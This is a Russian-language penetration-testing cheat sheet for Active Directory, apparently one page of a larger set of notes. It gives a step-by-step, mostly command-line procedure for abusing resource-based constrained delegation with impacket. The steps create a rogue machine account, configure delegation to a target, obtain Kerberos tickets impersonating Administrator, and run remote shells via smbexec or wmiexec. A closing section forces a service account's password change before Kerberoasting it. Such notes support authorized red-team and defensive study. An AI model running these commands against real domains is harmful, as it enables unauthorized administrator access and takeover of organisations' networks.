[← назад](README.md)

# Delegation & Resource-Based Constrained Delegation (RBCD)

Применимо, когда у скомпрометированной учётки есть права добавлять
компьютерные объекты в домен (`ms-DS-MachineAccountQuota > 0`) или писать
в `msDS-AllowedToActOnBehalfOfOtherIdentity` целевой машины.

## 1. Создать подконтрольный компьютерный объект
```bash
impacket-addcomputer -computer-name 'ATTACKERSYSTEM$' \
  -computer-pass '<password>' -dc-ip '<dc-ip>' \
  '<domain>/<user>:<password>'
```

## 2. Настроить RBCD с целевой машины на этот компьютер
```bash
impacket-rbcd -delegate-from 'ATTACKERSYSTEM$' -delegate-to '<TARGET-DC>$' \
  -action 'write' -dc-ip '<dc-ip>' '<domain>/<user>:<password>'
```

## 3. Получить service ticket с impersonation Administrator (S4U2Self/S4U2Proxy)
```bash
impacket-getST -spn 'cifs/<target-fqdn>' -impersonate Administrator \
  '<domain>/ATTACKERSYSTEM$:<password>' -dc-ip <dc-ip>
```
Можно так же через `svc.*` аккаунт напрямую, если у него уже есть
constrained delegation:
```bash
impacket-getST <domain>/<svc-user>:<password> -spn cifs/<target-fqdn> \
  -impersonate Administrator -dc-ip <dc-ip>
```

## 4. Использовать полученный ticket
```bash
export KRB5CCNAME=Administrator@cifs_<target-fqdn-underscored>@<REALM>.ccache
impacket-smbexec -k -no-pass <domain>/Administrator@<target-fqdn>
# или
impacket-wmiexec -k -no-pass <domain>/Administrator@<target-fqdn>
```

## Targeted Kerberoasting через смену пароля (см. kerberos-attacks.md)
Если есть `GenericWrite`/`ForceChangePassword` на сервисный аккаунт —
можно сменить ему пароль самостоятельно и затем Kerberoast-нуть его же
известным паролем, минуя brute force:
```bash
rpcclient -U "<DOMAIN>/<attacker>%<password>" <dc-ip>
#   setuserinfo2 <target_svc_user> 23 "<known_password>"
impacket-GetUserSPNs '<domain>/<target_svc_user>:<known_password>' \
  -dc-ip '<dc-ip>' -request
```
